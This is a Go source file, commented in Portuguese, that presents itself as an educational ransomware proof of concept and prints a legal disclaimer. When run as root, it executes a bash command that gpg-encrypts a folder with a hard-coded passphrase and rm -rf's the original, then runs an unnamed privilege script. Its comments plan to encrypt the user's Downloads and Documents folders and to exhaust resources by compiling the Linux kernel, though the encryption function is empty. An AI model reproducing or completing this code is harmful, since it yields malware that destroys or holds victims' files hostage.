//esse é um virus para estudos de ciber seguraça e analise de malware
package main

import(
  "fmt"
  "os"
 // "bytes"
  "os/exec"
)
func Aviso(){
	aviso := `
╔══════════════════════════════════════════════════════════════╗
║                     ⚠️  AVISO LEGAL  ⚠️                       ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  Este software é um PROVA DE CONCEITO (PoC) com fins         ║
║  EXCLUSIVAMENTE EDUCACIONAIS e de PESQUISA EM SEGURANÇA.     ║
║                                                              ║
║  ✅  Permitido: estudos, laboratório próprio, testes         ║
║     autorizados por escrito.                                 ║
║                                                              ║
║  ❌  PROIBIDO: uso em sistemas sem autorização, crimes       ║
║     cibernéticos, extorsão, roubo de dados, ransomware.      ║
║                                                              ║
║  ⚖️  Lei 12.737/2012 (Lei Carolina Dieckmann) - Art. 154-A  ║
║     Invadir dispositivo alheio: 1 ano  a 4 anos de prisão.  ║
            ║
║                                                              ║
║  O AUTOR NÃO SE RESPONSABILIZA POR USO INDEVIDO.            ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
`
fmt.Println(aviso)
}

func executa_script(){
	Dmd:=exec.Command("bash","../virus/test.sh")
	Dmd.Stdout=os.Stdout
	Dmd.Stderr=os.Stderr
	Dmd.Stdin=os.Stdin
}

//essa  funçao vai baixa o kernel linux (para compila a fim de cosumi memoria e armazenamento)
//tmb vai verifica se o compilador   gcc se as depetecia do compilador se git estao instalado
func cmd(script string){
	//vai causar negação de serviço sermelhate o atack ddos/dos


	CMD:=exec.Command("/bin/bash","-c",script)
		// Faz o programa usar o terminal
	CMD.Stdout = os.Stdout
	CMD.Stderr = os.Stderr
	CMD.Stdin = os.Stdin
	if err:= CMD.Run(); err!=nil{
		fmt.Print("teste")
	}
	
}


//essa funçao vai ciptrografa todos os arquivo da pasta Downloads e Documentos
func ciptografa(){
	
}


func verifica_root(){
  teste:= `
   tar -czf - test_poc | gpg --batch --yes --passphrase "Casa" -c -o test_poc.tar.gz.gpg && rm -rf test_poc
  chmod +x remover_privigelio.sh
  ./remover_privigelio.sh

   `

 if os.Geteuid()==0 {//verifica se o malware ta rodado como root
	cmd(teste)//se sim executa um script
	executa_script()
	 
	ciptografa()
	//fmt.Println(" acesso root")//o virus so executa se a vtima rodar em acesso root
 }else{
	 fmt.Println("por favor execute como root")
 }
 //fmt.Print("hello world")

}
func main(){

	Aviso()
	
	
	verifica_root()//se nao estiver sendo executado como root(premisao maxima linux) nao executa
}
